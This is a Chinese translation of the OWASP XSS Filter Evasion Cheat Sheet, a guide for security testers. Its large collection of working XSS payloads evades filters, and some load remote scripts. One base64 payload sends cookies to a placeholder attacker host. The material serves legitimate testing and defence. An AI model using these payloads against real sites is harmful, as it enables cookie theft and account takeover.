# XSS 過濾器規避 Cheat Sheet

## 簡介

本文是給應用程式安全專業人員的跨站腳本（Cross Site Scripting，XSS）測試指南。本 Cheat Sheet 最初是根據 RSnake 開創性的 XSS Cheat Sheet 而來，該文件先前位於：`http://ha.ckers.org/xss.html`。如今，OWASP Cheat Sheet Series 為使用者提供該文件經過更新與維護的版本。第一份 OWASP Cheat Sheet，也就是[跨站腳本防範](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)，就是受到 RSnake 的作品啟發，我們感謝 RSnake 帶來的靈感！

## 測試

本 Cheat Sheet 透過向測試人員提供一系列能繞過某些 XSS 防禦過濾器的 XSS 攻擊，說明輸入過濾對 XSS 而言是不完整的防禦。

### 不含過濾器規避的基本 XSS 測試

在這個基準測試中，請把只包含 `alert('XSS')` 的腳本放在你控制的 HTTPS 端點上。將下方的預留位置 URL 換成該腳本的 URL：

```html
<SCRIPT SRC=https://example.com/xss-test.js></SCRIPT>
```

請使用你已審查且可控制的腳本：[外部腳本會在被測試頁面的情境中執行](https://developer.mozilla.org/en-US/docs/Web/API/HTMLScriptElement/src#security_considerations)。可變動的第三方腳本可能改變測試期間實際執行的內容。

### XSS 定位器（Polyglot）

這項測試提供一個「polyglot 測試 XSS 酬載」，它能在多種情境中執行，包括 HTML、腳本字串、JavaScript 與 URL：

```js
javascript:/*--></title></style></textarea></script></xmp>
<svg/onload='+/"`/+/onmouseover=1/+/[*/[]/+alert(42);//'>
```

（根據 [Gareth Heyes](https://twitter.com/garethheyes) 的這則[推文](https://twitter.com/garethheyes/status/997466212190781445)）。

### 格式錯誤的 A 標籤

這項測試略過 [`href`](https://developer.mozilla.org/en-US/docs/Web/HTML/Element/a#href) 屬性，以示範使用事件處理常式的 XSS 攻擊：

```js
\<a onmouseover="alert(document.cookie)"\>xxs link\</a\>
```

Chrome 會自動為你補上遺漏的引號。如果你遇到問題，可以試著省略它們，Chrome 會在 URL 或腳本中為你正確放置遺漏的引號：

```js
\<a onmouseover=alert(document.cookie)\>xxs link\</a\>
```

（由 David Cross 提交，在 Chrome 上驗證）

### 格式錯誤的 IMG 標籤

這種 XSS 方法利用寬鬆的轉譯引擎，在 IMG 標籤內建立 XSS 向量（需要以引號包住）。我們相信這種做法最初是為了修正草率的程式寫法，同時它也會讓正確解析 HTML 標籤變得困難許多：

```html
<IMG """><SCRIPT>alert("XSS")</SCRIPT>"\>
```

（最初由 Begeek 發現，但經過整理與縮短，使其能在所有瀏覽器中運作）

### fromCharCode（字元碼轉換）

如果系統不允許任何種類的引號，你可以在 JavaScript 中對 `fromCharCode` 使用 `eval()`，來建立任何你需要的 XSS 向量：

```html
<a href="javascript:alert(String.fromCharCode(88,83,83))">Click Me!</a>
```

### 預設 SRC 標籤，以通過檢查 SRC 網域的過濾器

這種攻擊會繞過大多數 SRC 網域過濾器。在事件處理常式中插入 JavaScript 也適用於使用 Form、Iframe、Input、Embed 等元素的任何 HTML 標籤類型注入。這也允許針對標籤類型替換任何相關事件，例如 `onblur` 或 `onclick`，提供此處所列注入的大量變化：

```html
<IMG SRC=# onmouseover="alert('xxs')">
```

（由 David Cross 提交，Abdullah Hussam 編輯）

### 將 SRC 留空的預設 SRC 標籤

```html
<IMG SRC= onmouseover="alert('xxs')">
```

### 完全省略 SRC 的預設 SRC 標籤

```html
<IMG onmouseover="alert('xxs')">
```

### onerror 觸發 Alert

```html
<IMG SRC=/ onerror="alert(String.fromCharCode(88,83,83))"></img>
```

### IMG onerror 與 JavaScript Alert 編碼

```html
<img src=x onerror="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">
```

### 十進位 HTML 字元參照

由於在 `<IMG` 標籤內使用 `javascript:` 指示詞的 XSS 範例在 Firefox 上無法運作，這種做法使用十進位 HTML 字元參照作為變通方式：

```html

 <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;">Click Me!</a>
```

### 沒有結尾分號的十進位 HTML 字元參照

這通常能有效繞過尋找字串 `&\#XX;` 的 XSS 過濾器，因為大多數人不知道填補（padding）這回事，最多可以填補到總共 7 個數字字元。這對於以 `$tmp\_string =\~ s/.\*\\&\#(\\d+);.\*/$1/;` 這類字串進行解碼的過濾器也很有用，這類過濾器錯誤地假設需要分號才能結束 HTML 編碼的字串（這在實際環境中已被觀察到）：

```html
<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041">Click Me</a>
```

### 沒有結尾分號的十六進位 HTML 字元參照

這種攻擊對於字串 `$tmp\_string=\~ s/.\*\\&\#(\\d+);.\*/$1/;` 的過濾器也同樣可行，因為它假設井字號之後有一個數字字元，而這對十六進位 HTML 字元並不成立：

```html
<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29">Click Me</a>
```

### 嵌入的 Tab

這種做法會拆開 XSS 攻擊：

<!-- markdownlint-disable MD010-->
```html
 <a href="jav	ascript:alert('XSS');">Click Me</a>
```
<!-- markdownlint-enable MD010-->

### 嵌入的已編碼 Tab

這種做法同樣可以拆開 XSS：

```html
 <a href="jav&#x09;ascript:alert('XSS');">Click Me</a>
```

### 嵌入換行以拆開 XSS

雖然有些防禦者聲稱字元 09-13（十進位）中的任何一個都能用於這種攻擊，但這是不正確的。只有 09（水平 tab）、10（換行）與 13（歸位）有效。請參閱 [ASCII 表](https://man7.org/linux/man-pages/man7/ascii.7.html)以供參考。接下來的四個 XSS 攻擊範例說明這個向量：

```html
<a href="jav&#x0A;ascript:alert('XSS');">Click Me</a>
```

#### 範例 1：以嵌入的歸位字元拆開 XSS 攻擊

（注意：上面的寫法讓這些字串比實際需要的更長，因為零是可以省略的。我經常看到過濾器假設十六進位與十進位編碼必須是兩到三個字元。真正的規則是 1 到 7 個字元。）：

```html
<a href="jav&#x0D;ascript:alert('XSS');">Click Me</a>
```

#### 範例 2：以 Null 拆開 JavaScript 指示詞

Null 字元同樣可以作為 XSS 向量，但不像上面那樣，你需要使用 Burp Proxy 之類的工具直接注入它們，或在 URL 字串中使用 `%00`，或者如果你想自己寫注入工具，可以使用 vim（`^V^@` 會產生 null），或使用下列程式將它產生到文字檔中。Null 字元 `%00` 更有用，並曾以這個範例的變形幫助我繞過某些真實世界的過濾器：

```sh
perl -e 'print "<IMG SRC=java\0script:alert(\"XSS\")>";' > out
```

#### 範例 3：在圖片中的 JavaScript 之前放空白與 Meta 字元以進行 XSS

如果過濾器的樣式比對沒有考慮 `javascript:` 一詞中的空白（這是正確的，因為那樣不會被轉譯），卻錯誤地假設引號與 `javascript:` 關鍵字之間不能有空白，這種做法就很有用。實際情況是，你可以使用十進位 1 到 32 之間的任何字元：

```html
<a href=" &#14;  javascript:alert('XSS');">Click Me</a>
```

#### 範例 4：非字母非數字的 XSS

Firefox 的 HTML 解析器假設在 HTML 關鍵字之後，非字母非數字的字元是無效的，因此將它視為 HTML 標籤之後的空白或無效的詞元（token）。問題在於，有些 XSS 過濾器假設它們要尋找的標籤是被空白拆開的。例如 `\<SCRIPT\\s` != `\<SCRIPT/XSS\\s`：

```html
<SCRIPT/XSS SRC="http://xss.rocks/xss.js"></SCRIPT>
```

基於與上面相同的概念，但更進一步擴展，使用 Rsnake 的 fuzzer。Gecko 轉譯引擎允許在事件處理常式與等號之間使用除了字母、數字或包覆字元（例如引號、角括號等）之外的任何字元，使其更容易繞過跨站腳本的封鎖。請注意，這也適用於重音符（grave accent）字元，如這裡所示：

```html
<BODY onload!#$%&()*~+-_.,:;?@[/|\]^`=alert("XSS")>
```

Yair Amit 指出，Trident（IE）與 Gecko（Firefox）轉譯引擎之間的行為略有不同，允許在標籤與參數之間只放一個斜線而不需空白。如果系統不允許空白，這在攻擊中可能很有用：

```html
<SCRIPT/SRC="http://xss.rocks/xss.js"></SCRIPT>
```

### 多餘的開啟括號

這個 XSS 向量可以擊敗某些偵測引擎，這些引擎的運作方式是檢查成對的開啟與關閉角括號，然後比較其內的標籤，而不是使用更有效率的演算法，例如尋找開啟角括號與相關標籤之完整字串比對的 [Boyer-Moore](https://en.wikipedia.org/wiki/Boyer%E2%80%93Moore_string-search_algorithm)（當然是在解除混淆之後）。雙斜線會將結尾多餘的括號註解掉，以抑制 JavaScript 錯誤：

```html
<<SCRIPT>alert("XSS");//\<</SCRIPT>
```

（由 Franz Sedlmaier 提交）

### 沒有結尾的 Script 標籤

在 Firefox 中，你其實不需要這個 XSS 向量的 `\></SCRIPT>` 部分，因為 Firefox 假設關閉 HTML 標籤是安全的，並為你加上結尾標籤。與下一個不影響 Firefox 的攻擊不同，這個方法不需要在它下方有任何額外的 HTML。如果需要，你可以加上引號，但通常不需要：

```html
<SCRIPT SRC=http://xss.rocks/xss.js?< B >
```

### Script 標籤中的協定解析

這個特定變形部分基於下方 Ozh 的協定解析繞過，它在 IE 與相容模式的 Edge 中有效。然而，這在空間有限的地方特別有用，當然，你的網域越短越好。無論編碼類型為何，`.j` 都是有效的，因為瀏覽器在 SCRIPT 標籤的情境中知道它：

```html
<SCRIPT SRC=//xss.rocks/.j>
```

（由 Łukasz Pilorz 提交）

### 跳脫 JavaScript 的跳脫字元

如果應用程式被寫成會在 JavaScript 內輸出某些使用者資訊（如下所示：`<SCRIPT>var a="$ENV{QUERY\_STRING}";</SCRIPT>`），而你想在其中注入自己的 JavaScript，但伺服器端應用程式會跳脫某些引號，你可以透過跳脫它們的跳脫字元來規避。注入之後，它會讀成 `<SCRIPT>var a="\\\\";alert('XSS');//";</SCRIPT>`，最終取消對雙引號的跳脫，並讓 XSS 向量被觸發。XSS 定位器使用的就是這個方法：

```js
\";alert('XSS');//
```

另一種方式是，如果內嵌資料已套用正確的 JSON 或 JavaScript 跳脫，但沒有套用 HTML 編碼，可以結束腳本區塊並啟動你自己的：

```js
</script><script>alert('XSS');</script>
```

### 結束 Title 標籤

這是一個簡單的 XSS 向量，它會關閉 `<TITLE>` 標籤，使其能包覆惡意的跨站腳本攻擊：

```html
</TITLE><SCRIPT>alert("XSS");</SCRIPT>
```

#### INPUT 圖片

```html
<INPUT TYPE="IMAGE" SRC="javascript:alert('XSS');">
```

#### BODY 圖片

```html
<BODY BACKGROUND="javascript:alert('XSS')">
```

#### IMG Lowsrc 屬性

```html
<IMG LOWSRC="javascript:alert('XSS')">
```

### SVG Object 標籤

```js
<svg/onload=alert('XSS')>
```

### ECMAScript 6

```js
Set.constructor`alert\x28document.domain\x29
```

### BODY 標籤

這種攻擊不需要使用任何 `javascript:` 或 `<SCRIPT...` 的變形就能完成 XSS 攻擊。Dan Crowley 指出，你可以在等號之前放一個空白（`onload=` != `onload =`）：

```html
<BODY ONLOAD=alert('XSS')>
```

#### 使用事件處理常式的攻擊

HTML 事件處理常式屬性，例如 `onclick`、`onload` 與 `onerror`，在被觸發時可以執行 JavaScript。這些 `on*` 屬性幾乎可以用在任何 HTML 元素上，而且隨著時間推移，可能會引入新的事件處理常式。因此，依名稱封鎖事件處理常式並不是防止跨站腳本（XSS）攻擊的可靠方式，因為新的或被忽略的處理常式可能繞過這類限制。

更多資訊請參閱 [MDN Event Handler Attributes](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Attributes#event_handler_attributes)。有關有效的 XSS 防範技術，請參閱 [OWASP 跨站腳本防範 Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)。

#### BGSOUND

```js
<BGSOUND SRC="javascript:alert('XSS');">
```

#### & 符號與 JavaScript 引入（includes）

```html
<BR SIZE="&{alert('XSS')}">
```

#### STYLE 樣式表

```html
<LINK REL="stylesheet" HREF="javascript:alert('XSS');">
```

### 遠端樣式表

只要使用像遠端樣式表這麼簡單的東西，你就可以引入 XSS，因為樣式參數可以使用嵌入的運算式重新定義。這只在 IE 中有效。請注意，頁面上沒有任何東西顯示有引入 JavaScript。注意：所有這些遠端樣式表範例都使用 body 標籤，所以除非頁面上除了向量本身之外還有一些內容，否則不會有效；因此如果頁面原本是空白的，你需要在頁面中加入一個字母才能讓它運作：

```html
<LINK REL="stylesheet" HREF="http://xss.rocks/xss.css">
```

#### 遠端樣式表（第二部分）

這與上面的運作方式相同，但使用 `<STYLE>` 標籤而不是 `<LINK>` 標籤）。這個向量的一個小變形曾被用來入侵 Google Desktop。順帶一提，如果向量後面緊接著有 HTML 可以將它關閉，你可以移除結尾的 `</STYLE>` 標籤。如果你的跨站腳本攻擊中不能有等號或斜線，這就很有用，而這種情況在真實世界中至少出現過一次：

```html
<STYLE>@import'http://xss.rocks/xss.css';</STYLE>
```

### 使用 Background-image 的 STYLE 標籤

```html
<STYLE>.XSS{background-image:url("javascript:alert('XSS')");}</STYLE><A CLASS=XSS></A>
```

### 使用 Background 的 STYLE 標籤

```html
<STYLE type="text/css">BODY{background:url("javascript:alert('XSS')")}</STYLE>
<STYLE type="text/css">BODY{background:url("<javascript:alert>('XSS')")}</STYLE>
```

### US-ASCII 編碼

這種攻擊使用 7 位元而非 8 位元的格式錯誤 ASCII 編碼。這種 XSS 方法可能繞過許多內容過濾器，但只有在主機以 US-ASCII 編碼傳送，或你自己設定編碼時才有效。它對於繞過網頁應用程式防火牆（WAF）的 XSS 規避，比對於繞過伺服器端過濾器的規避更有用。Apache Tomcat 是已知唯一預設仍以 US-ASCII 編碼傳送的伺服器。

```js
¼script¾alert(¢XSS¢)¼/script¾
```

### META

Meta refresh 的奇特之處在於它不會在標頭中傳送 referrer，所以它可用於需要擺脫參照 URL 的某些類型攻擊：

```html
<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:alert('XSS');">
```

#### 使用 Data 的 META

Data 指示詞 URL 協定方案。這種攻擊方法很不錯，因為它沒有任何可見的東西含有 SCRIPT 一詞或 JavaScript 指示詞，因為它使用了 base64 編碼。更多細節請參閱 [RFC 2397](https://datatracker.ietf.org/doc/html/rfc2397)。

```html
<META HTTP-EQUIV="refresh" CONTENT="0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K">
```

#### 帶有額外 URL 參數的 META

如果目標網站試圖檢查 URL 開頭是否包含 `<http://>;`，你可以使用下列技巧規避這項過濾規則：

```html
<META HTTP-EQUIV="refresh" CONTENT="0; URL=http://;URL=javascript:alert('XSS');">
```

（由 Moritz Naumann 提交）

### IFRAME

如果允許 iFrame，也會有許多其他 XSS 問題：

```html
<IFRAME SRC="javascript:alert('XSS');"></IFRAME>
```

### 以事件為基礎的 IFRAME

IFrame 與大多數其他元素可以使用像下面這樣以事件為基礎的惡搞：

```html
<IFRAME SRC=# onmouseover="alert(document.cookie)"></IFRAME>
```

（由 David Cross 提交）

### FRAME

Frame 與 iFrame 有相同種類的 XSS 問題

```html
<FRAMESET><FRAME SRC="javascript:alert('XSS');"></FRAMESET>
```

### TABLE

```html
<TABLE BACKGROUND="javascript:alert('XSS')">
```

#### TD

就像上面一樣，TD 也容易受到含有 JavaScript XSS 向量的 BACKGROUND 攻擊：

```html
<TABLE><TD BACKGROUND="javascript:alert('XSS')">
```

### DIV

#### DIV 背景圖片（Background-image）

```html
<DIV STYLE="background-image: url(javascript:alert('XSS'))">
```

#### 含 Unicode XSS 漏洞利用的 DIV Background-image

這經過稍微修改，以混淆 URL 參數：

```html
<DIV STYLE="background-image:\0075\0072\006C\0028'\006a\0061\0076\0061\0073\0063\0072\0069\0070\0074\003a\0061\006c\0065\0072\0074\0028.1027\0058.1053\0053\0027\0029'\0029">
```

（原始漏洞由 Renaud Lifchitz 發現，是 Hotmail 的漏洞）

### OBJECT 標籤

如果系統允許物件，你也可以透過 APPLET 標籤注入能感染使用者的病毒酬載等。被連結的檔案實際上是可以包含你的 XSS 的 HTML 檔案：

```html
<OBJECT TYPE="text/x-scriptlet" DATA="http://xss.rocks/scriptlet.html"></OBJECT>
```

### 內嵌含有 XSS 向量的 SVG（EMBED）

這種攻擊只在 Firefox 中有效：

```html
<EMBED SRC="data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==" type="image/svg+xml" AllowScriptAccess="always"></EMBED>
```

（感謝 nEUrOO 提供這個）

### 假設你只能放入少數字元，而且它會過濾 `.js`

這種攻擊讓你可以將你的 JavaScript 檔案重新命名為圖片，作為 XSS 向量：

```html
<SCRIPT SRC="http://xss.rocks/xss.jpg"></SCRIPT>
```

### 使用 HTML 引號包覆的 XSS

這種攻擊最初是在 IE 中測試的，所以實際效果可能因人而異。對於允許 `<SCRIPT>` 但透過正規表示式過濾器 `/\<script\[^\>\]+src/i` 不允許 `<SCRIPT SRC...` 的網站，要執行 XSS，請這樣做：

```html
<SCRIPT a=">" SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

如果你要在允許 `<SCRIPT>`、但因為某個正規表示式過濾器 `/\<script((\\s+\\w+(\\s\*=\\s\*(?:"(.)\*?"|'(.)\*?'|\[^'"\>\\s\]+))?)+\\s\*|\\s\*)src/i` 而不允許 `\<script src...` 的網站上執行 XSS（這是很重要的一個，因為這個正規表示式在實際環境中已被看到）：

```html
<SCRIPT =">" SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

另一個規避相同過濾器的 XSS：`/\<script((\\s+\\w+(\\s\*=\\s\*(?:"(.)\*?"|'(.)\*?'|\[^'"\>\\s\]+))?)+\\s\*|\\s\*)src/i`：

```html
<SCRIPT a=">" '' SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

還有另一個規避相同過濾器的 XSS：`/\<script((\\s+\\w+(\\s\*=\\s\*(?:"(.)\*?"|'(.)\*?'|\[^'"\>\\s\]+))?)+\\s\*|\\s\*)src/i`

一般而言，我們不討論緩解技術，但如果你仍想允許 `<SCRIPT>` 標籤、卻不允許遠端腳本，唯一能阻止這個 XSS 範例的是狀態機（state machine）（當然，如果它們允許 `<SCRIPT>` 標籤，還有其他方法可以繞過），請使用這個：

```html
<SCRIPT "a='>'" SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

還有最後一個規避 `/\<script((\\s+\\w+(\\s\*=\\s\*(?:"(.)\*?"|'(.)\*?'|\[^'"\>\\s\]+))?)+\\s\*|\\s\*)src/i` 的 XSS 攻擊，使用重音符（同樣不適用於 Firefox）：

<!-- markdownlint-disable MD038-->
```html
<SCRIPT a=`>` SRC="httx://xss.rocks/xss.js"></SCRIPT>
```
<!-- markdownlint-enable MD038-->

這是一個 XSS 範例，在正規表示式不會抓出成對的引號、而是會找出任何引號而不當地終止參數字串時有效：

```html
<SCRIPT a=">'>" SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

這個 XSS 仍然讓我擔心，因為除非封鎖所有主動內容，否則幾乎不可能阻止它：

```html
<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="httx://xss.rocks/xss.js"></SCRIPT>
```

### URL 字串規避

如果以程式方式禁止 `http://www.google.com/`，下列攻擊就有效：

#### IP 與主機名稱的差異

```html
<A HREF="http://66.102.7.147/">XSS</A>
```

#### URL 編碼

```html
<A HREF="http://%77%77%77%2E%67%6F%6F%67%6C%65%2E%63%6F%6D">XSS</A>
```

#### DWORD 編碼

注意：DWORD 編碼還有其他變形，更多細節請參閱下方的 IP 混淆計算器：

```html
<A HREF="http://1113982867/">XSS</A>
```

#### 十六進位編碼

如你在第二位數字所見，每個數字允許的總大小大約在 240 個字元左右，而且因為十六進位數字介於 0 與 F 之間，第三個十六進位引用中的前導零並不是必需的：

```html
<A HREF="http://0x42.0x0000066.0x7.0x93/">XSS</A>
```

#### 八進位編碼

同樣地，填補是被允許的，不過每一類（如 A 類、B 類等）的總字元數必須保持在 4 個以上：

```html
<A HREF="http://0102.0146.0007.00000223/">XSS</A>
```

#### Base64 編碼

```html
<img onload="eval(atob('ZG9jdW1lbnQubG9jYXRpb249Imh0dHA6Ly9saXN0ZXJuSVAvIitkb2N1bWVudC5jb29raWU='))">
```

#### 混合編碼

讓我們混合並搭配進位制編碼，再加入一些 tab 與換行（為什麼瀏覽器允許這樣，我永遠不會知道）。只有在以引號包住時，tab 與換行才有效：

<!-- markdownlint-disable MD010-->
```html
<A HREF="h
tt  p://6	6.000146.0x7.147/">XSS</A>
```
<!-- markdownlint-enable MD010-->

#### 協定解析繞過

`//` 會被轉譯為 `http://`，這又省下幾個位元組。這在空間有限時也非常方便（少兩個字元可以幫上大忙），並且可以輕易繞過像 `(ht|f)tp(s)?://` 這樣的正規表示式（感謝 Ozh 提供其中一部分）。你也可以將 `//` 改為 `\\\\`。不過你確實需要保留這些斜線，否則這會被解讀為相對路徑 URL：

```html
<A HREF="//www.google.com/">XSS</A>
```

#### 移除 CNAME

與上面的 URL 結合時，對於已正確設定的伺服器，移除 `www.` 還能再省下 4 個位元組，總共節省 9 個位元組：

```html
<A HREF="http://google.com/">XSS</A>
```

為絕對 DNS 多加一個點：

```html
<A HREF="http://www.google.com./">XSS</A>
```

#### JavaScript 連結位置

```html
<A HREF="javascript:document.location='http://www.google.com/'">XSS</A>
```

#### 以內容取代作為攻擊向量

<!-- markdownlint-disable MD010-->
假設 `http://www.google.com/` 被以程式方式取代為空。類似的攻擊向量已被用來對付數個不同的真實世界 XSS 過濾器，方法是利用轉換過濾器本身（這裡是一個範例）來協助建立攻擊向量，`java&\#x09;script:` 被轉換為 `java	script:`，這在 IE 中可被轉譯：
<!-- markdownlint-enable MD010-->

```html
<A HREF="http://www.google.com/ogle.com/">XSS</A>
```

### 以 HTTP 參數污染協助 XSS

如果網站上的內容分享流程如下所示實作，這種攻擊就會有效。有一個 `Content` 頁面，其中包含一些由使用者提供的內容，而這個頁面也包含一個連到 `Share` 頁面的連結，讓使用者選擇他們喜愛的社群分享平台來分享它。開發人員對 `Content` 頁面中的 `title` 參數做了 HTML 編碼以防範 XSS，但基於某些原因，他們沒有對這個參數做 URL 編碼以防範 HTTP 參數污染。最後，他們認為既然 `content_type` 的值是常數，而且永遠是整數，所以他們沒有在 `Share` 頁面中對 `content_type` 做編碼或驗證。

#### Content 頁面原始碼

```html
a href="/Share?content_type=1&title=<%=Encode.forHtmlAttribute(untrusted content title)%>">Share</a>
```

#### Share 頁面原始碼

```js
<script>
var contentType = <%=Request.getParameter("content_type")%>;
var title = "<%=Encode.forJavaScript(request.getParameter("title"))%>";
...
//some user agreement and sending to server logic might be here
...
</script>
```

#### Content 頁面輸出

如果攻擊者將不受信任的內容標題設為 `This is a regular title&content_type=1;alert(1)`，`Content` 頁面中的連結會是這樣：

```html
<a href="/share?content_type=1&title=This is a regular title&amp;content_type=1;alert(1)">Share</a>
```

#### Share 頁面輸出

而在 Share 頁面的輸出可能是這樣：

```js
<script>
var contentType = 1; alert(1);
var title = "This is a regular title";
…
//some user agreement and sending to server logic might be here
…
</script>
```

因此，在這個範例中，主要的缺陷在於信任 `Share` 頁面中的 content_type，而沒有適當的編碼或驗證。HTTP 參數污染可能將 XSS 缺陷從反射型 XSS 提升為儲存型 XSS，進而增加其影響。

## 舊版瀏覽器向量

這些歷史範例依賴較舊的 Internet Explorer/Trident 或 Firefox/Gecko 引擎與文件模式的特性。不應假設它們能在目前主流的瀏覽器中運作。Microsoft Edge 仍可針對設定的舊式網站，透過 [IE 模式](https://learn.microsoft.com/en-us/deployedge/edge-ie-mode)使用 Trident 引擎，但任何個別範例是否受到支援，取決於其文件模式與設定。現代應用程式應使用[跨站腳本防範 Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) 中的防禦指引。

Microsoft 記載了舊版的 [DYNSRC 圖片屬性](https://learn.microsoft.com/en-us/openspecs/ie_standards/ms-html401e/3c2d4dc2-2b1d-4673-ab29-faae5d6ca314)、[CSS expressions](https://learn.microsoft.com/en-us/openspecs/ie_standards/ms-css21e/817246d7-d470-4401-871a-41b97a844d7e)、[HTML Component behaviors](https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/platform-apis/ff975596%28v%3Dvs.85%29)、[XML data islands](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/ms766512%28v%3Dvs.85%29)，以及 [HTML+TIME](https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/platform-apis/ms533611%28v%3Dvs.85%29)。Mozilla 記載了 [Firefox 67 對 `-moz-binding` 的限制](https://developer.mozilla.org/en-US/docs/Mozilla/Firefox/Releases/67)。

### Internet Explorer 與 Trident

#### 半開的 HTML/JavaScript XSS 向量

據報告適用於舊版 IE/Trident 的 HTML 解析器；這個不完整的圖片標籤依賴後面的標記來關閉它。

```html
<IMG SRC="`<javascript:alert>`('XSS')"
```

#### IMG Dynsrc 屬性

已棄用的 `DYNSRC` 圖片屬性是由 IE 引入的；這個 JavaScript URL 說明了一種歷史上的 IE 向量。

```html
<IMG DYNSRC="javascript:alert('XSS')">
```

#### List-style-image 清單樣式圖片

只有舊版 IE 會執行設定為清單項目符號圖片的 `javascript:` URL。

```html
<STYLE>li {list-style-image: url("javascript:alert('XSS')");}</STYLE><UL><LI>XSS</br>
```

#### 圖片中的 VBscript

IE 時代的 `vbscript:` URL 處理，並不是現代瀏覽器支援的一般功能。

```html
<IMG SRC='vbscript:msgbox("XSS")'>
```

#### 拆開 JavaScript 以進行 XSS 的 STYLE 標籤

舊版 IE 會執行這個經過跳脫的 `@import` URL，有時會陷入無止境的警示迴圈。

```html
<STYLE>@im\port'\ja\vasc\ript:alert("XSS")';</STYLE>
```

#### 拆開運算式的 STYLE 屬性

對舊版 IE 文件模式中使用的專有 CSS `expression()` 語法進行混淆。

```html
<IMG STYLE="xss:expr/*XSS*/ession(alert('XSS'))">
```

（由 Roman Ivanov 建立）

#### 含運算式的 IMG STYLE

一種經過混淆的 CSS `expression()` 變形，可能讓舊版 IE 陷入警示迴圈。

```html
exp/*<A STYLE='no\xss:noxss("*//*");
xss:ex/*XSS*//*/*/pression(alert("XSS"))'>
```

#### 帶有 STYLE 屬性的匿名 HTML

舊版 IE 會在未知的 HTML 元素名稱上解析專有的 CSS 運算式。

```html
<XSS STYLE="xss:expression(alert('XSS'))">
```

#### 本機 htc 檔案

舊版 IE 支援 `behavior:` 對 HTML Component（`.htc`）檔案的參照；其行為取決於被參照的元件。

```html
<XSS STYLE="behavior: url(xss.htc);">
```

#### DIV Background-image 加上額外字元

舊版 IE 接受在 `url(` 與 `javascript:` URL 之間有額外字元，例如空白、控制字元與引號，這有助於躲過過濾器。

```html
<DIV STYLE="background-image: url(javascript:alert('XSS'))">
```

#### DIV 運算式（Expression）

舊版 IE 文件模式中專有 CSS `expression()` 語法的範例。

```html
<DIV STYLE="width: expression(alert('XSS'));">
```

#### Downlevel-Hidden 區塊

IE 的條件式註解在較舊的 Trident 文件模式中會被解讀。

```js
<!--[if gte IE 4]>
<SCRIPT>alert('XSS');</SCRIPT>
<![endif]-->
```

#### BASE 標籤（歷史上的 IE 行為）

在某些設定中，舊版 IE 會對照 `javascript:` 基底 URL 解析像 `images/image.jpg` 這樣的相對圖片路徑。`//` 會將路徑的其餘部分註解掉。

```html
<BASE HREF="javascript:alert('XSS');//">
```

#### 含 CDATA 混淆的 XML Data Island

IE 時代的 XML data island 可以透過專有的資料繫結屬性暴露 HTML。

```html
<XML ID="xss"><I><B><IMG SRC="javas<!-- -->cript:alert('XSS')"></B></I></XML>
<SPAN DATASRC="#xss" DATAFLD="B" DATAFORMATAS="HTML"></SPAN>
```

#### 以 XML data island 產生、內含嵌入 JavaScript 的本機託管 XML

一個相關的 IE XML data-island 範例，使用同一伺服器的 XML 來源。

```html
<XML SRC="xsstest.xml" ID=I></XML>
<SPAN DATASRC=#I DATAFLD=C DATAFORMATAS=HTML></SPAN>
```

#### XML 中的 HTML+TIME

IE 專屬的 HTML+TIME 行為與命名空間已經過時。

```html
<HTML><BODY>
<?xml:namespace prefix="t" ns="urn:schemas-microsoft-com:time">
<?import namespace="t" implementation="#default#time2">
<t:set attributeName="innerHTML" to="XSS<SCRIPT DEFER>alert("XSS")</SCRIPT>">
</BODY></HTML>
```

<!-- textlint-disable terminology -->
（這就是 Grey Magic 入侵 Hotmail 與 Yahoo! 的方式）
<!-- textlint-enable terminology -->

### 較舊的 Firefox 與 Gecko

#### 較舊 Firefox/Gecko 中的 CSS -moz-binding

這種歷史上的 XBL 繫結技術依賴較舊的 Gecko。Firefox 67 將 `-moz-binding` 限制在具特權的瀏覽器與使用者代理程式樣式表。

```html
<STYLE>BODY{-moz-binding:url("http://xss.rocks/xssmoz.xml#xss")}</STYLE>
```

## 字元跳脫序列

以下是字元 `\<` 在 HTML 與 JavaScript 中所有可能的組合。其中大多數不會直接被轉譯，但如上所見，其中許多在特定情況下可以被轉譯。

- `<`
- `%3C`
- `&lt`
- `&lt;`
